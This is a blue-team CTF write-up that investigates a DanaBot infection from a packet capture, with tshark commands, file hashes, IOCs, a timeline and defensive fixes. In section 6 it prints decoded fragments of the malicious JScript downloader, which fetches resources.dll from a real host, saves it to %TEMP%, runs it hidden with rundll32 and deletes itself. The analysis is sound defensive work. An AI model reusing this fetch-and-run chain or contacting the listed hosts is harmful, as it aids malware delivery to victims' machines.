# DanaBot Infection: Obfuscated JavaScript Downloader to DLL and C2, PCAP Investigation

*Source: [DanaBot](https://cyberdefenders.org/blueteam-ctf-challenges/danabot/), CyberDefenders (Network Forensics, Easy)*

| | |
|---|---|
| **Category** | Network forensics / malware traffic |
| **Evidence** | `205-DanaBot.pcap` (13,900 packets, 15 MB, 24 minutes) |
| **Tools** | tshark, capinfos, 7-Zip, file, sha256sum / md5sum, webcrack (JavaScript deobfuscator) |
| **Environment** | Google Colab (disposable cloud Linux runtime) |
| **MITRE ATT&CK** | [T1204.002](https://attack.mitre.org/techniques/T1204/002/) Malicious File · [T1059.007](https://attack.mitre.org/techniques/T1059/007/) JavaScript · [T1027](https://attack.mitre.org/techniques/T1027/) Obfuscated Files or Information · [T1105](https://attack.mitre.org/techniques/T1105/) Ingress Tool Transfer · [T1218.011](https://attack.mitre.org/techniques/T1218/011/) Rundll32 · [T1070.004](https://attack.mitre.org/techniques/T1070/004/) File Deletion |
| **Date** | December 2026 |

## Summary

The SOC detected suspicious network activity from a workstation and reported that sensitive company data had been stolen. The packet capture covers 24 minutes of traffic from one internal Windows host, **10.2.14.101**, on 14 February 2024.

The first event in the capture is the victim opening `portfolio.serveirc.com/login.php` (**62.173.142.148**), a page on a free dynamic-DNS name. Instead of a login page, the server returned a file named **allegato_708.js** ("allegato" is Italian for "attachment"). This JavaScript file was heavily obfuscated. Decoded without being run, it turned out to be a downloader: executed by Windows Script Host (**wscript.exe**), it downloads `http://soundata.top/resources.dll` (188.114.97.3), saves it under a random name in the user's `%TEMP%` folder, launches it hidden with **rundll32.exe**, and deletes itself. The 11.9 MB DLL download is visible in the capture one minute after the lure.

About 90 seconds after the DLL arrived, the victim opened long, encrypted connections to **195.133.88.98** and **91.201.67.85**, two addresses that were never looked up by name. They last until the end of the capture and are assessed as DanaBot command-and-control (C2) traffic, the channel through which the stolen data would have left. This last part is inferred, because the traffic is encrypted.

Weaknesses that made the attack possible: users can reach dynamic-DNS and newly registered domains, `.js` files run on double-click, DLLs can be downloaded over plain HTTP, rundll32 can load DLLs from `%TEMP%`, and workstations can connect directly to arbitrary internet IPs.

## Scenario and objectives

The SOC found that a machine had been compromised and that sensitive company information had been stolen. A packet capture of the traffic was provided, to be combined with threat intelligence. The goals:

- Identify how the attacker got initial access and what was delivered
- Identify and fingerprint each malicious file, and how it was executed
- Explain how the breach unfolded after the infection

## Environment and setup

The lab archive was not opened on the local machine. It was uploaded unopened to a Google Colab notebook, a disposable cloud Linux runtime, and all analysis was done there. Lines starting with `!` in a Colab cell run as shell commands. The malicious files were only read, never executed; they are Windows files and cannot run on the Linux runtime.

```bash
!apt-get -qq update && apt-get -qq install -y tshark p7zip-full > /dev/null
!tshark -v | head -1
!7z x 205-DanaBot.zip -p'<lab password>' -olab -y
!ls -laR lab
```

TShark 4.2.2 installed correctly (the "W: Skipping acquire" line is a harmless warning about an extra package source that Colab sets up for R). The archive extracted cleanly to the nested path `lab/temp_extract_dir/temp_extract_dir/205-DanaBot.pcap`. To avoid retyping it, the path was stored in a Python variable `P`, which Colab substitutes into every later command as `{P}`.

![Tool installation; TShark 4.2.2 responds](images/01-tool-install.png)

![Password-protected extraction with 7-Zip](images/02-extraction.png)

![File listing showing the extracted PCAP](images/03-file-listing.png)

## Investigation

### 1. Capture triage: what is in the PCAP?

First, the big picture: capture metadata, which protocols are present, and which hosts talk to each other.

```python
P = "lab/temp_extract_dir/temp_extract_dir/205-DanaBot.pcap"
```
```bash
!capinfos {P}
!tshark -r {P} -qz io,phs
!tshark -r {P} -qz conv,ip
```

**Findings.** The capture holds 13,900 packets (15 MB) recorded on 14 February 2024 from 16:25:53 to 16:50:17, about 24 minutes. The window is short, so the infection and what followed it must both be inside it. (The SHA-256 shown is the fingerprint of the capture file itself, not of any malware.)

![capinfos metadata for 205-DanaBot.pcap](images/04-capinfos.png)

The protocol hierarchy shows that almost all traffic is TCP (13,611 frames), and most of it is TLS (1,056 frames, encrypted): we can see who talked, but not what was said. Only 8 frames are plain HTTP, which is readable, so if a file was downloaded over HTTP it can be seen and extracted there. DNS (144 frames) will let us put names on IP addresses. The rest (NBNS, LLMNR, mDNS, SSDP, SMB browser, IGMP, ARP) is normal Windows local-network chatter, and QUIC (64 frames) is most likely the browser talking to Google.

![Top of the protocol hierarchy: DNS 144, TCP 13,611, HTTP 8 frames](images/05-protocol-hierarchy.png)

![Rest of the protocol hierarchy (TLS 1,056 frames) and the start of the IPv4 conversation table](images/06-protocol-hierarchy-conversations.png)

In the conversation table, every row includes 10.2.14.101. It is a private address, it starts the requests and DNS lookups, and it talks to Microsoft and Google like a normal Windows PC, so it is the single victim the capture was taken for. Three external addresses stand out:

| Conversation | Frames | Bytes | Start (s) | Duration (s) |
|---|---|---|---|---|
| 10.2.14.101 ↔ 188.114.97.3 | 9,711 | 12 MB (almost all to the victim) | 61.69 | 109.94 |
| 10.2.14.101 ↔ 195.133.88.98 | 1,579 | 1,097 kB | 156.82 | 1,116.48 |
| 10.2.14.101 ↔ 91.201.67.85 | 315 | 77 kB | 160.40 | 1,302.84 |

188.114.97.3 sent a large download early in the capture. About 90 seconds later, 195.133.88.98 and 91.201.67.85 started small, steady connections that lasted almost until the end (~19 and ~22 minutes). That timing looks like "malware downloaded, then malware calls home", but at this stage it was only a hypothesis based on volume and timing. All other peers are Microsoft, Akamai and Google ranges, the local gateway 10.2.14.1, multicast and broadcast.

![Rest of the conversation table: Microsoft, Akamai and Google ranges, the local gateway, multicast and broadcast](images/07-conversations.png)

### 2. Initial access and the second download

To confirm or reject the hypothesis, the next step listed what the victim actually requested over HTTP, the DNS answers (name to IP), and the TLS server names. Even encrypted HTTPS sends the site name in clear text at the start of the connection (SNI), so this names the encrypted conversations too.

```bash
!tshark -r {P} -Y "http.request" -T fields -e frame.number -e frame.time_relative -e ip.dst -e http.host -e http.request.method -e http.request.uri
!tshark -r {P} -Y "dns.flags.response==1" -T fields -e frame.time_relative -e dns.qry.name -e dns.a | head -40
!tshark -r {P} -Y "tls.handshake.extensions_server_name" -T fields -e frame.time_relative -e ip.dst -e tls.handshake.extensions_server_name | sort -u -k3 | head -40
```

**Findings.** Most HTTP lines are normal (SSDP device discovery, a DigiCert certificate check, Windows' connectivity test). Two requests matter:

- **Frame 6, at 0.34 s**, the very first event in the capture: `GET /login.php` on **portfolio.serveirc.com** (62.173.142.148), resolved by DNS at 0.15 s. serveirc.com is a free dynamic-DNS service (No-IP), where anyone can create a subdomain in minutes, and it is widely abused for malware.
- **Frame 250, at 61.8 s:** `GET /resources.dll` on **soundata.top** (188.114.97.3), resolved at 61.7 s. This is the 12 MB seen in the conversation table. A website handing out a DLL over plain HTTP is not normal browsing.

Between these two requests there is only Microsoft and Google background traffic, with no page or link that leads to soundata.top, and people do not download raw DLLs while browsing. Something already on the machine fetched it, and the only earlier event is the login.php visit. The order therefore makes **62.173.142.148** the initial access address, and the second file is a **.dll** (confirmed by content in section 4).

All TLS server names belong to legitimate Microsoft and Google services. 195.133.88.98 and 91.201.67.85 appear in neither the DNS answers nor the TLS names: the victim connected to them directly by IP address. Normal software almost always uses names; malware with hard-coded C2 addresses does not.

![HTTP requests (frame 6 GET /login.php; frame 250 GET /resources.dll) and the start of the DNS answers](images/08-http-requests-dns.png)

![Remaining DNS answers and the start of the TLS server names](images/09-dns-tls-names.png)

![TLS server names: only Microsoft and Google services](images/10-tls-server-names.png)

### 3. What the lure delivered

A request is only an attempt; the server's reply shows what was delivered. The first command lists every HTTP reply with its status, content type, size and the request it answers; the second prints all header lines of the reply from 62.173.142.148.

```bash
!tshark -r {P} -Y "http.response" -T fields -e frame.number -e ip.src -e http.response.code -e http.content_type -e http.content_length_header -e http.response_for.uri -E header=y
!tshark -r {P} -Y "http.response and ip.src==62.173.142.148" -T fields -e http.response.line
```

**Findings.**

| Frame | From | Code | Content type | Size | Answer to |
|---|---|---|---|---|---|
| 11 | 62.173.142.148 | 200 | application/octet-stream | (chunked) | portfolio.serveirc.com/login.php |
| 230 | 192.229.221.95 | 200 | application/ocsp-response | 471 | ocsp.digicert.com (normal) |
| 9952 | 188.114.97.3 | 200 | application/octet-stream | 11,922,432 | soundata.top/resources.dll |
| 10144 | 23.10.249.35 | 200 | text/plain | 22 | msftconnecttest.com (normal) |

A real login page would come back as `text/html`. The reply to `/login.php` is `application/octet-stream` ("raw file, save it"), from nginx/1.14.0 (Ubuntu), one second after the capture starts, and its headers include `Content-disposition: attachment;filename=allegato_708.js`. The "login page" was a lure that made the browser save a file named **allegato_708.js**. A `.js` file is JScript, which Windows runs directly with Windows Script Host when it is double-clicked. The DLL download also succeeded (200), and its 11,922,432 bytes match the 12 MB in the conversation table. No size is shown for frame 11 because the reply was sent with chunked transfer encoding.

![HTTP responses: login.php answered with application/octet-stream; resources.dll answered 200 with 11,922,432 bytes](images/11-http-responses.png)

![Reply header Content-disposition: attachment;filename=allegato_708.js](images/12-content-disposition.png)

### 4. Extracting the files and their hashes

Both files were rebuilt from the traffic, identified by content rather than name, and fingerprinted. `--export-objects http` does the same as Wireshark's File > Export Objects > HTTP, including reassembling the chunked reply.

```bash
!mkdir -p objs && tshark -r {P} -q --export-objects http,objs
!ls -la objs
!file objs/*
!sha256sum objs/*
!md5sum objs/*
```

**Findings.**

- tshark names exported files after the URL, so allegato_708.js was saved as `login.php` (5,558 bytes). The content, and therefore the hash, is the same as the file the victim received. `file` reports "JavaScript source, ASCII text, with very long lines (5558), with no line terminators": the whole script is on a single line, a strong sign of obfuscation.
- `resources.dll` is exactly 11,922,432 bytes, the size the server announced, so it is complete. `file` reports "PE32 executable (DLL) (GUI) Intel 80386, for MS Windows", a real Windows DLL, which confirms the extension `.dll` by content.
- **SHA-256 of allegato_708.js:** `847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268`
- **MD5 of resources.dll:** `e758e07113016aca55d9eda2b0ffeebe`

At this point it was still not proven that the script is what downloaded the DLL, so the next step was to read it.

![Exported HTTP objects with sizes, SHA-256 and MD5 hashes](images/13-exported-objects-hashes.png)

![File types: login.php is one-line JavaScript; resources.dll is a PE32 Windows DLL](images/14-file-types.png)

### 5. Inside the script: obfuscation

The single line was broken into 200-character pieces to read it, and the script was searched for URLs, the objects a Windows script uses to control the system, and the programs commonly used to launch a DLL.

```bash
!fold -w 200 objs/login.php | head -40
!grep -oiE "https?://[^\"' ]+|ActiveXObject|WScript[A-Za-z.]*|rundll32|regsvr32|powershell|\.dll|\.exe" objs/login.php | sort | uniq -c
```

**Findings.** The code is obfuscated in the style of obfuscator.io: a function `_0x23c2` holding an array of scrambled strings, a `parseInt` / `push` / `shift` loop that shuffles the array at start-up, the Base64 alphabet, and a `charCodeAt` / XOR / `%0x100` loop, which is RC4 decryption. Each string is fetched through a decoder call such as `_0x10ab20(0x151,'V6of')`, meaning "decrypt string 0x151 with key V6of". grep found no URL, no `.dll` and no `rundll32`; only `ActiveXObject` (2) and `WScript` (4) are readable.

An empty search therefore does not mean the script is harmless: the important strings are encrypted inside it. What remained readable still says a lot. `ActiveXObject` is how a Windows script creates system objects (file access, running programs), and the `WScript` object only exists when the script is run by Windows Script Host (wscript.exe or cscript.exe), so the script was built to run on Windows outside a browser.

![Obfuscated JavaScript (string array, rotation loop, Base64 + RC4 decoder) and the grep count](images/15-obfuscated-js.png)

### 6. Deobfuscation and execution

The strings were decrypted statically with **webcrack**, an open-source tool built to reverse obfuscator.io. It finds the string array and decoder, decrypts every string and puts it back into readable code, without executing the malicious logic (`ActiveXObject` and `WScript` do not exist on Linux, so nothing could run by accident).

```bash
!npm install -g webcrack > /dev/null 2>&1
!webcrack objs/login.php -o deob
!cat deob/deobfuscated.js
```

**Findings.** webcrack found the string array `_0x23c2` (50 strings, rotated) and the decoder `_0x57c2`, and inlined 41 decoded strings. The decoded script:

| # | Decoded code | Meaning |
|---|---|---|
| 1 | `_0x414360(10)` builds 10 random letters + `".dll"` | Random file name, different on every victim |
| 2 | `var _0x23d4f8 = "http://soundata.top/resources.dll"` | The second-stage URL, stored inside the first file |
| 3 | `Scripting.FileSystemObject.GetSpecialFolder(2) + "\\" + name` | Save path in folder 2 = the user's `%TEMP%` folder |
| 4 | `WScript.CreateObject("MSXML2.XMLHTTP")`, `Open("GET", url)`, `Send()` | The script downloads the DLL itself, without a browser |
| 5 | `if (Status == 200)`: `ADODB.Stream`, `Type = 1`, `Write(ResponseBody)`, `SaveToFile(path, 2)` | If the download succeeded, write it to disk as binary |
| 6 | `WScript.CreateObject("Wscript.Shell").Run("rundll32.exe /B " + path + ",start", 0, true)` | Launch the DLL's `start` function with rundll32.exe in a hidden window (0) |
| 7 | `FileSystemObject.DeleteFile(WScript.ScriptFullName)` | The script deletes itself to remove evidence |

This proves that allegato_708.js fetched and launched resources.dll: the link between the two stages is no longer an inference, and it explains the GET at 61.8 s and the 200 reply the script checks for.

There are two executions in this chain. The DLL is run by **rundll32.exe**, which is written in the code. The `.js` file itself is executed by **wscript.exe**. That name does not appear in the code; it is deduced from it: the script calls `WScript.CreateObject` and `WScript.ScriptFullName`, and the `WScript` object only exists inside Windows Script Host. When a user double-clicks a `.js` file, Windows opens it with wscript.exe by default (cscript.exe is only used from a command prompt).

![webcrack log (string array _0x23c2, decoder _0x57c2, 41 strings inlined) and the start of the decoded script](images/16-webcrack-log.png)

![Decoded script: download of http://soundata.top/resources.dll to %TEMP%, launch with rundll32.exe hidden, then self-deletion](images/17-decoded-script.png)

### 7. After the infection: command-and-control traffic

Going back to the conversation table with the full picture: the DLL arrived between 61.7 s and about 172 s, and the connections to 195.133.88.98 (from 156.8 s) and 91.201.67.85 (from 160.4 s) began right after it and lasted until the end of the capture. Both were contacted by bare IP address, with no DNS lookup and no TLS name. This is consistent with the DanaBot DLL contacting its C2 servers through hard-coded addresses and, per the scenario, sending out stolen data. The content is encrypted, so their role is an assessment rather than something shown in the capture.

Overall, the attacker used four separate pieces of infrastructure: a disposable lure server on dynamic DNS (62.173.142.148), a small obfuscated downloader (allegato_708.js), a payload server behind Cloudflare (188.114.97.3, soundata.top) serving the DLL, and two C2 servers (195.133.88.98, 91.201.67.85). Splitting the chain this way keeps the bait small and free of malware, lets the payload be swapped at any time, and means that blocking one piece does not stop the others.

## Indicators of compromise

| Type | Value | Role |
|---|---|---|
| Domain | `portfolio.serveirc.com` | Lure page (dynamic DNS) |
| IP | `62.173.142.148` | Lure server |
| File | `allegato_708.js` (SHA-256 `847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268`) | Obfuscated JavaScript downloader |
| Domain | `soundata.top` | Payload server |
| IP | `188.114.97.3` | Payload server (Cloudflare) |
| File | `resources.dll` (MD5 `e758e07113016aca55d9eda2b0ffeebe`) | DLL payload |
| IP | `195.133.88.98` | Suspected C2 |
| IP | `91.201.67.85` | Suspected C2 |

## Attack timeline

Times are seconds from the start of the capture (14 Feb 2024, 16:25:53).

| Time | Stage | Event |
|---|---|---|
| 0.15 s | Initial access | DNS lookup of portfolio.serveirc.com → 62.173.142.148 |
| 0.34 s (frame 6) | Initial access | Victim requests `/login.php`; the server returns allegato_708.js as an attachment (frame 11) |
| 0.34–61 s | Execution | The user runs the `.js`; wscript.exe executes it (inferred from the code; not visible in a PCAP) |
| 61.7 s | Execution | DNS lookup of soundata.top → 188.114.97.3 |
| 61.8 s (frame 250) | Execution | The script downloads `/resources.dll` (11,922,432 bytes, 200 OK at frame 9952) |
| after download | Execution / defense evasion | DLL saved in `%TEMP%` under a random name, run hidden by rundll32.exe; the script deletes itself (from the decoded code) |
| 156.8 s | Command and control | First long-lived connection to 195.133.88.98 (~19 min), by IP only (inferred C2) |
| 160.4 s | Command and control | Second long-lived connection to 91.201.67.85 (~22 min), by IP only (inferred C2) |
| to 1,463 s | Exfiltration (per scenario) | Encrypted C2 traffic continues until the capture ends |

## Key commands and filters

`{P}` is the PCAP path variable.

| # | Command | Purpose |
|---|---|---|
| 1 | `tshark -r {P} -Y "http.request" -T fields -e frame.number -e frame.time_relative -e ip.dst -e http.host -e http.request.method -e http.request.uri` | Lists every readable web request in time order: revealed the lure (`/login.php`) and the payload (`/resources.dll`) |
| 2 | `tshark -r {P} -Y "http.response and ip.src==62.173.142.148" -T fields -e http.response.line` | Prints the lure server's reply headers, including Content-disposition with the file name |
| 3 | `mkdir -p objs && tshark -r {P} -q --export-objects http,objs`<br>`file objs/*`<br>`sha256sum objs/*`<br>`md5sum objs/*` | Rebuilds the delivered files, identifies them by content and fingerprints them |
| 4 | `tshark -r {P} -Y "dns.flags.response==1" -T fields -e frame.time_relative -e dns.qry.name -e dns.a \| head -40` | Maps names to IPs; IPs with no lookup (195.133.88.98, 91.201.67.85) point to hard-coded C2 |
| 5 | `webcrack objs/login.php -o deob`<br>`cat deob/deobfuscated.js` | Statically decodes the obfuscated JavaScript: proved the download URL, the rundll32 launch and the WScript dependency |

**Wireshark equivalents:**

| Filter / action | Shows |
|---|---|
| `http.request` (Statistics > HTTP > Requests) | Readable web requests per host |
| `http.response and ip.src==62.173.142.148`, then Follow > HTTP Stream | The Content-disposition header with the file name |
| File > Export Objects > HTTP | Saves allegato_708.js (listed as login.php) and resources.dll |
| `dns.flags.response==1` and `tls.handshake.extensions_server_name` | Names behind each IP |
| `ip.addr==195.133.88.98 \|\| ip.addr==91.201.67.85` (Statistics > Conversations) | The suspected C2 sessions and their durations |

## Lesson learned

**An empty search does not mean "nothing there".** When grep found no URL, no `.dll` and no `rundll32` in the script, it would have been easy to conclude that the script was not the downloader. In fact, every important string was encrypted inside the file, which is exactly what the obfuscation is for. Only after decoding the script statically with webcrack could the link between the two files be proven and the execution method be seen. A related point: the decoded code names rundll32.exe, but that is the process that runs the DLL, not the script. Keeping apart what is shown (rundll32.exe in the code) and what is deduced (wscript.exe from the WScript objects) avoided mixing up the two executions in the chain.

## Weaknesses exploited and how to fix them

| Stage | Weakness | Defense |
|---|---|---|
| Lure | Users can reach dynamic-DNS and newly registered domains (serveirc.com, .top) | Web filter or DNS policy that blocks or alerts on dynamic-DNS providers and newly registered domains |
| Execution | `.js` files run with wscript.exe on double-click | Associate `.js`/`.jse`/`.vbs` with Notepad, or disable Windows Script Host for standard users |
| Download | A script can fetch a DLL over plain HTTP | Web proxy blocking executable and DLL downloads over HTTP and from uncategorised sites |
| DLL launch | rundll32.exe can load a DLL from `%TEMP%` | EDR or AppLocker / WDAC rules that alert on or block rundll32 loading DLLs from user-writable folders |
| C2 | Workstations can connect directly to arbitrary internet IPs | Egress filtering through a proxy; alert on outbound sessions to IPs with no preceding DNS lookup |

## Detection opportunities

- **Network:** an HTTP reply with `application/octet-stream` and a `.js` file name in Content-Disposition; a `.dll` downloaded over HTTP shortly after; long-lived TLS sessions to IPs that were never resolved by DNS.
- **Host:** wscript.exe spawning rundll32.exe; rundll32.exe loading a randomly named DLL from `%TEMP%` with the export `start`; a `.js` file deleting itself.
- **Threat intelligence:** the hashes and network indicators above can be checked on VirusTotal and added to blocklists.

## Limitations

- wscript.exe is deduced from the script's use of the WScript object and from Windows' default handling of `.js` files. A packet capture does not contain process names; a sandbox process tree (VirusTotal or ANY.RUN) would confirm it.
- The role of 195.133.88.98 and 91.201.67.85 as DanaBot C2, and the theft of data over them, is inferred from timing and behaviour (they start right after the DLL, use bare IPs and stay connected). Their content is encrypted and was not decrypted.
- The identification of resources.dll as DanaBot comes from the lab context; the DLL was not analysed further. A hash lookup would confirm the malware family.
- The capture does not show how the victim reached the lure link (for example a phishing email), only the visit itself.
